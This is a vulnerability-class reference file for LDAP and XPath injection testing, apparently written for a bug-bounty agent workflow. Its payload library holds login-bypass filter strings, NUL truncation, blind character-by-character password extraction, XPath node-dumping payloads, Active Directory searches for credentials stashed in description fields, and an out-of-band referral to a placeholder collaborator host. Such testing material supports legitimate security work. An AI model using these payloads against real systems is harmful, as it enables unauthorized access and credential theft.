# LDAP Injection (+ XPath Injection) — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus (hunt-ldap) + writeups corpus. Reference material
> only — NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.
>
> Grounding note: LDAP injection is rarely disclosed with verbatim payloads on public platforms
> (most live on internal-pentest reports). This file is grounded in OWASP WSTG-INPV-06, PortSwigger
> Web Security Academy's LDAP injection labs, and RFC 4515 filter grammar — not invented report IDs.

## Attacker Model

Corporate SSO / intranet login pages (often legacy Java/Spring/PHP), Windows+IIS "integrated"
directory auth, `/people`/`/address-book`/org-chart "find a colleague" features, and any XML-backed
auth/config store (XPath injection) build a search filter or XML query by string-concatenating
user input. LDAP auth-bypass = Critical. Blind attribute exfiltration of secrets = High. AD
enumeration alone = Medium-High.

## CRITICAL distinction — Active Directory vs generic LDAP

Do not conflate the two; they behave very differently.

| | Generic LDAP (OpenLDAP, 389-DS, ApacheDS) | Active Directory |
|---|---|---|
| Password attribute | `userPassword` — may hold `{SSHA}`/`{MD5}`/`{CRYPT}`, **readable** if ACL allows | `unicodePwd` — **write-only**, never returned by any search |
| Hash exfil via injection | Possible where ACLs leak `userPassword` | **Not possible** — no readable hash attribute |
| Useful enum attrs | `uid`, `cn`, `mail`, `userPassword` | `sAMAccountName`, `userPrincipalName`, `memberOf`, `description`/`info` (admins often stash plaintext secrets here) |

**Never claim blind LDAP injection yields AD password hashes.** Against AD the win is enumeration
and auth bypass, not hash dumping. The hash-exfil technique applies only to non-AD directories.

## Testing Checklist

1. Capture a baseline (valid-format username, wrong password) response: status/size/timing.
2. Send a single unbalanced `)` — a safe (escaping) app returns the identical baseline; an
   injectable app throws a filter-syntax error or a different size/status. This single-paren tell
   is the cleanest LDAP-injection signal and is worth keeping as evidence.
3. Confirm the LDAP special-character set is unescaped: `* ( ) \` and NUL. If any raw character
   changes behavior vs its escaped form (`\2a \28 \29 \5c \00`), the input reaches the filter
   unescaped.
4. Distinguish **search-filter injection** (`(attr=VALUE)` context, payloads use `* ( ) & | !`)
   from **DN injection** (`uid=VALUE,ou=people,dc=corp` context, `, = + " \ < > ;` matter and `*`
   is NOT a wildcard) — the payloads do not transfer between the two.
5. For blind exfil, build a **paired true/false oracle** (a known-true filter and a known-false
   filter on a public attribute) before trusting raw response-size diffing — size alone is noisy
   (WAF banners, CSRF tokens, timestamps).
6. Repeat each positive character 3x before accepting it; confirm the false-control still reads
   false between rounds (a WAF block can look identical to a match).
7. Test XPath injection separately on any XML-backed auth/config store — XPath has NO comment
   syntax, so quotes/brackets must stay balanced or you get a parse error, not silent truncation.

## Technique / Payload Library

**LDAP filter grammar (RFC 4515):** typical login filter `(&(uid=<USERNAME>)(userPassword=<PASSWORD>))`.
`&`=AND, `|`=OR, `!`=NOT, prefix/Polish notation, every sub-filter parenthesized. To inject: escape
the current group, inject your own logic, and leave the overall parenthesis count balanced or the
server throws a syntax error instead of executing.

**Auth-bypass username payloads** (balance your parens against what the app appends after your input):
```
admin*                              -- simple wildcard suffix, lowest-noise, try first
admin))(|(uid=*                     -- close uid + close &, open OR uid=*
*)(uid=*))(|(uid=*                  -- full always-true, self-balancing classic
admin)(!(userPassword=ZZZ))         -- AND NOT a password that's never set -> always true
```
**NUL-truncate the password clause (C-backed LDAP servers):** `admin)(uid=*))%00` as username.

**Blind exfil (non-AD `userPassword` / any attribute), oracle-based char-by-char:**
```
TRUE-class:  admin)(uid=*))(|(uid=*
FALSE-class: admin)(uid=NONEXIST_ZZZ))(|(uid=NONEXIST_ZZZ
```
Extract: `(&(uid=admin)(userPassword=<PREFIX><CHAR>*))` — test each candidate char, compare its
response size against the established TRUE/FALSE classes, not an absolute guess.

**XPath injection (XML-backed auth, no comment syntax exists — keep quotes/brackets balanced):**
```
' or '1'='1
' or ''='
admin' or '1'='1' or 'a'='b
x'] | //user/* | //user[name()='x        -- blind: dump all user nodes
*[contains(name(),'pass')]               -- node-name discovery
```

**AD enumeration via wildcard count oracle:**
```
(sAMAccountName=<prefix>*)
```
Establish a ~0 control count for an unlikely prefix, then sweep a-z and compare. Pivot to
`(memberOf=*Domain Admins*)` and `(description=*pw*)`/`(description=*pass*)` — admins frequently
stash plaintext credentials in description/info fields.

**OOB confirmation (decisive for blind cases):** some JNDI/LDAP stacks resolve a referral —
`(uid=*))(referral=ldap://<COLLABORATOR>/x)` triggers a DNS/LDAP hit at your Collaborator domain,
which is server-side proof with zero ambiguity. Treat any Collaborator interaction as gold-standard
over length-only inference.

## Known False-Positive Patterns

- Both a "true-class" and a "false-class" payload "succeeding" means you found a broken endpoint
  (fails open on everything), not LDAP injection — the negative control must actually fail.
- An unbalanced resulting filter (you didn't account for what the app appends after your input)
  produces a syntax error that looks like a block, not a bypass.
- Claiming "AD hash exfil" when you never enumerated AD-specific attributes — `unicodePwd` is
  write-only; there is no readable AD password attribute over LDAP, full stop.
- Length-jitter from the injected character itself is the #1 false positive in blind exfil —
  always repeat each positive 3x.

## Evidence Requirements

- The always-true payload returns a valid authenticated session (cookie + access to a post-login
  resource) AND the same request with one paren removed returns a filter-syntax error — proving
  the filter parsed and executed, not that the app fell open on every input.
- A negative-control payload of the same shape returns the failure response.
- For blind exfil: 3x-stable recovered characters, verified by a direct lookup or by using the
  recovered value in the auth-bypass payload.

## Related Writeups

- `writeups/processed/cross-site-scripting-xss-searching-for-xss-found-ldap-injection.md` — an XSS
  hunt on a login/search surface surfaced LDAP injection instead; worth re-testing LDAP whenever an
  XSS probe on a directory-backed search produces an unexpected filter-syntax error.

## Sources

- `D:\Dev\HUNTING\skills2\skills2\hunt-ldap\SKILL.md`
- OWASP WSTG-INPV-06 (LDAP Injection Testing), PortSwigger Web Security Academy (LDAP injection), RFC 4515
